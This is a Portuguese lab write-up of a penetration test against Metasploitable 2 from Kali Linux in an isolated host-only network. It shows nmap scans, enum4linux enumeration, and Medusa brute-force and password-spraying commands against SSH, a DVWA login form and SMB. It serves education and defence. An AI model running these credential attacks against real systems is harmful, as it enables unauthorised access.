# Laboratório de Pentest: Kali Linux & Metasploitable 2

Documentação prática das etapas de reconhecimento, enumeração, força bruta e acesso remoto realizadas em ambiente controlado utilizando **Kali Linux** contra a máquina alvo **Metasploitable 2.0**.

---

## 1. Ambiente e Topologia

O laboratório foi configurado no **Oracle VirtualBox** utilizando uma rede isolada (**Host-Only**):

- **Atacante:** `kali-linux-2026.3-virtualbox-amd64` (8192 MB RAM, 4 CPUs, Adaptador Host-Only) — IP `192.168.56.100`
- **Alvo:** `MetaSploitable2.0` — IP `192.168.56.101` (verificado com `ip a` na interface `eth0`)

---

## 2. Etapas Realizadas

### 2.1. Descoberta de Rede e Reconhecimento

Varredura na sub-rede Host-Only para identificar os hosts ativos e seus respectivos sistemas operacionais/serviços:

```bash
nmap -A 192.168.56.0/24
```

- Identificação dos hosts ativos na rede (`192.168.56.1` como host Windows, `192.168.56.100` como Kali Linux e `192.168.56.101` como Metasploitable 2).

### 2.2. Enumeração de Portas e Serviços

Varredura direcionada ao alvo `192.168.56.101` para identificar versões de serviços e scripts padrão:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

Principais portas e serviços identificados no alvo:
- **21/tcp (FTP):** `vsftpd 2.3.4` (com login anônimo permitido — código `230`)
- **22/tcp (SSH):** `OpenSSH 4.7p1 Debian 8ubuntu1`
- **23/tcp (Telnet):** `Linux telnetd`
- **25/tcp (SMTP):** `Postfix smtpd`
- **53/tcp (DNS):** `ISC BIND 9.4.2`
- **80/tcp (HTTP):** `Apache httpd 2.2.8`
- **111/tcp (RPC):** `rpcbind 2`
- **139/tcp e 445/tcp (SMB):** `Samba smbd 3.X - 4.X`

### 2.3. Acesso e Exploração via FTP

Conexão ao serviço FTP do alvo utilizando as credenciais `msfadmin`:

```bash
ftp 192.168.56.101
```

- Login realizado com sucesso (`230 Login successful`).
- Navegação pelos diretórios do sistema (`ls`, `cd vulnerable`, `cd samba`, `cd 3.0.20`, `cd /`).

### 2.4. Ataque de Força Bruta em SSH (Medusa)

Execução de ataque de dicionário contra o serviço SSH utilizando listas de usuários (`user.txt`) e senhas (`pass.txt`):

```bash
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M ssh -t 6
```

- **Resultado:** Credencial válida encontrada — Usuário: `msfadmin` | Senha: `msfadmin` (`[SUCCESS]`).

### 2.5. Acesso Remoto via SSH

Ao tentar conectar normalmente com `ssh msfadmin@192.168.56.101`, o cliente moderno do Kali Linux recusou a negociação por conta do algoritmo de chave legado do servidor (`ssh-rsa`, `ssh-dss`).

Para contornar a incompatibilidade no laboratório, foi especificada a opção de algoritmo legado:

```bash
ssh -o HostKeyAlgorithms=+ssh-rsa msfadmin@192.168.56.101
```

- Acesso obtido ao shell do `metasploitable` e listagem inicial do diretório do usuário (`ls -al`).

### 2.6. Teste de Força Bruta Web no DVWA (`Medusa` + DevTools)

Inspeção da requisição `POST` de login do **DVWA** (`http://192.168.56.101/dvwa/login.php`) pela aba **Network** do navegador para identificar os parâmetros do formulário (`username`, `password`, `Login`).

Em seguida, execução do `medusa` com o módulo `http`:

```bash
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6
```

- **Observação de aprendizado:** O módulo `http` do Medusa exibiu avisos (`WARNING: Invalid method: PAGE/FORM/FAIL`), o que gerou falsos positivos (`[SUCCESS]` em várias combinações devido ao comportamento de redirecionamento `302` da página).

### 2.7. Enumeração SMB/NetBIOS (`enum4linux`)

Enumeração completa de informações SMB, usuários, compartilhamentos e políticas de senha no alvo `192.168.56.101`, salvando a saída em arquivo:

```bash
enum4linux -a 192.168.56.101 | tee enun4_output.txt
```

Principais informações coletadas:
- **Workgroup / Servidor:** `WORKGROUP` / `METASPLOITABLE` (`Samba 3.0.20-Debian`)
- **Sessão Nula:** O servidor permite sessões anônimas (`username ''`, `password ''`).
- **Compartilhamentos (Shares):** Identificados `print$`, `tmp` (com acesso de mapeamento e listagem liberados — `Mapping: OK`, `Listing: OK`), `opt`, `IPC$` e `ADMIN$`.
- **Usuários e Grupos:** Listagem de contas do sistema (como `msfadmin`, `user`, `root`, `postgres`, `tomcat55`, `service`) e enumeração via **RID cycling**.
- **Política de Senhas:** Tamanho mínimo de 5 caracteres e complexidade desabilitada.

### 2.8. Listagem de Compartilhamentos e Password Spraying em SMB (`smbclient` e `Medusa`)

Listagem dos compartilhamentos SMB autenticando como `msfadmin`:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

- Além dos compartilhamentos padrão (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`), foi identificado o diretório pessoal **`msfadmin`** (`Home Directories`).

Em seguida, execução de ataque de *password spraying* no serviço SMB utilizando o módulo `smbnt` do Medusa:

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

- **Resultado:** Credencial válida confirmada — Usuário: `msfadmin` | Senha: `msfadmin` (`[SUCCESS (ADMIN$ - Access Allowed)]`).

---

## 3. Conclusão

Todas as atividades foram executadas em ambiente de laboratório isolado (**VirtualBox Host-Only**), demonstrando o fluxo prático de reconhecimento, enumeração de serviços e testes de autenticação em sistemas vulneráveis para fins educacionais.
